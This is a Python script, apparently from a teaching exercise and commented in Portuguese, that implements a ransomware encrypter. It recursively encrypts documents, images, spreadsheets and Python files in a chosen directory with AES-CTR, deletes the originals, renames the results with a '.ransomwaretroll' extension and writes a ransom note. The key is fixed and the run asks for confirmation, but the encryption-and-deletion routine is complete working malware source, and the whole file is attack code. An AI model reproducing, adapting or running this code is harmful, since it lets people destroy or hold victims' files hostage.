import os
import pyaes

def encrypt_file(file_path, key):
    """
    Criptografa um arquivo usando AES-CTR
    """
    try:
        # Abrir o arquivo original
        with open(file_path, "rb") as file:
            file_data = file.read()
        
        # Criar o objeto AES no modo CTR
        aes = pyaes.AESModeOfOperationCTR(key)
        
        # Criptografar os dados
        encrypted_data = aes.encrypt(file_data)
        
        # Criar o nome do arquivo criptografado
        encrypted_file_name = f"{file_path}.ransomwaretroll"
        
        # Salvar o arquivo criptografado
        with open(encrypted_file_name, "wb") as encrypted_file:
            encrypted_file.write(encrypted_data)
        
        # Remover o arquivo original
        os.remove(file_path)
        
        print(f"[OK] Arquivo criptografado: {file_path} -> {encrypted_file_name}")
        return True
        
    except Exception as e:
        print(f"[ERRO] Falha ao criptografar {file_path}: {e}")
        return False

def encrypt_directory(directory_path, key):
    """
    Criptografa todos os arquivos .txt de um diretório
    """
    extensions_to_encrypt = ['.txt', '.doc', '.docx', '.pdf', '.jpg', 
                            '.jpeg', '.png', '.xlsx', '.pptx', '.py']
    count = 0
    
    for root, dirs, files in os.walk(directory_path):
        for file in files:
            file_path = os.path.join(root, file)
            # Verificar se o arquivo já está criptografado
            if not file_path.endswith('.ransomwaretroll'):
                _, ext = os.path.splitext(file_path)
                if ext.lower() in extensions_to_encrypt:
                    if encrypt_file(file_path, key):
                        count += 1
    
    return count

def create_ransom_note():
    """
    Cria uma nota de resgate
    """
    note_content = """
    ╔══════════════════════════════════════════════════════════╗
    ║                    ARQUIVOS CRIPTOGRAFADOS               ║
    ╚══════════════════════════════════════════════════════════╝
    
    Seus arquivos foram criptografados com sucesso!
    
    Para descriptografar, execute o decrypter.py
    
    Chave de descriptografia: testeransomwares
    
    Não tente modificar os arquivos - você pode perdê-los permanentemente.
    
    ══════════════════════════════════════════════════════════
    """
    
    with open("README_RANSOM.txt", "w") as f:
        f.write(note_content)
    
    print("[INFO] Nota de resgate criada: README_RANSOM.txt")

def main():
    print("="*60)
    print("   RANSOMWARE EDUCACIONAL - ENCRYPTER (PyAES)")
    print("="*60)
    
    # Chave fixa para demonstração
    key = b"testeransomwares"
    
    print(f"\n[INFO] Chave de criptografia: {key.decode('utf-8')}")
    print("[INFO] MANTENHA ESTA CHAVE EM SEGURANÇA!")
    
    # Diretório alvo
    target_dir = input("\n[?] Diretório para criptografar (padrão: ./): ") or "./"
    
    if not os.path.exists(target_dir):
        print("[ERRO] Diretório não encontrado!")
        return
    
    # Confirmar operação
    print(f"\n[!] ATENÇÃO: Todos os arquivos em '{target_dir}' serão criptografados!")
    confirm = input("[?] Continuar? (s/N): ")
    
    if confirm.lower() != 's':
        print("[INFO] Operação cancelada.")
        return
    
    # Criptografar arquivos
    print(f"\n[INFO] Iniciando criptografia em: {target_dir}")
    count = encrypt_directory(target_dir, key)
    
    # Criar nota de resgate
    create_ransom_note()
    
    print(f"\n[SUCESSO] {count} arquivos criptografados!")
    print("[ALERTA] Não perca a chave de descriptografia!")

if __name__ == "__main__":
    main()
